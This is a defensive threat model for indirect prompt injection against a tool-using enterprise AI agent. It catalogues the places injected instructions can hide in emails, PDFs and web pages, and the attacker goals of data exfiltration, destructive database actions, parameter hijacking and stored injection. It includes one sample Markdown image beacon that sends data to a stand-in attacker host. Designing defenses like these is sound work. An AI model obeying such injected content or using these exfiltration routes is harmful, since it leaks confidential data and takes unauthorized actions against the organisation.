# Formal Threat Model — Indirect Prompt Injection in Tool-Using AI Agents

## 1. System Model & Trust Boundaries
An enterprise AI assistant (`CorpAssist`) operates over three distinct trust zones:

| Zone | Tools | Trust / Sensitivity | Risk |
| :--- | :--- | :--- | :--- |
| **Untrusted Ingestion** | `read_email`, `parse_pdf`, `fetch_webpage` | `UNTRUSTED` / `PUBLIC` | Attacker-controlled text, HTML, PDF streams & metadata |
| **Confidential Internal Read** | `query_db` | `TRUSTED` / `CONFIDENTIAL` | Holds PII, salaries, API keys, and Canary tokens |
| **Privileged Egress & State Mutation** | `send_email`, `http_post`, `update_db`, `delete_record` | `TRUSTED` / `HIGH` impact | External exfiltration or destructive state changes |

## 2. Attacker Capabilities & Goals
* **No control** over System Prompt, tool schemas, or the User Prompt.
* **Full control** over third-party content ingested via Email, PDF (`white_text`, `tiny_font`, `metadata`, `footer`), or Web (`html_comment`, `hidden_div`, `alt_text`, `json_ld`).
* **Attack Goals**:
  1. `data_exfiltration`: Force confidential DB reads + exfiltrate via `send_email`, `http_post`, or Markdown image beacon (`![x](https://evil.test/?d=...)`).
  2. `unauthorized_action`: Trigger destructive `delete_record` or unauthorized `update_db`.
  3. `parameter_hijacking`: Keep legitimate tool intent while swapping recipient/bank account parameters.
  4. `stored_injection`: Poison persistent internal `notes` table to trigger delayed attacks in later sessions.

## 3. Defense-in-Depth Principle (Probabilistic + Deterministic)
Prompt-level defenses alone (`L1` Spotlighting, `L2` Classifier) are probabilistic and can be bypassed by sophisticated social engineering (`L3`) or obfuscation (`L4`). AgentShield resolves this by combining:
- **Control/Data Plane Isolation (`L3` Dual-LLM)**: A Privileged Planner plans tools and never inspects raw untrusted text; a tool-less Quarantined Reader extracts passive JSON fields.
- **Deterministic Non-Bypassable Enforcement (`L4` Taint & Policy Firewall + `L5` Output DLP)**: Enforced in Python outside the LLM via Capability Locking (`P1`), Allowlists (`P2`), Information Flow Control (`P3`), Untrusted-driven High-Impact Guards (`P4`), and Egress/Canary DLP (`L5`).
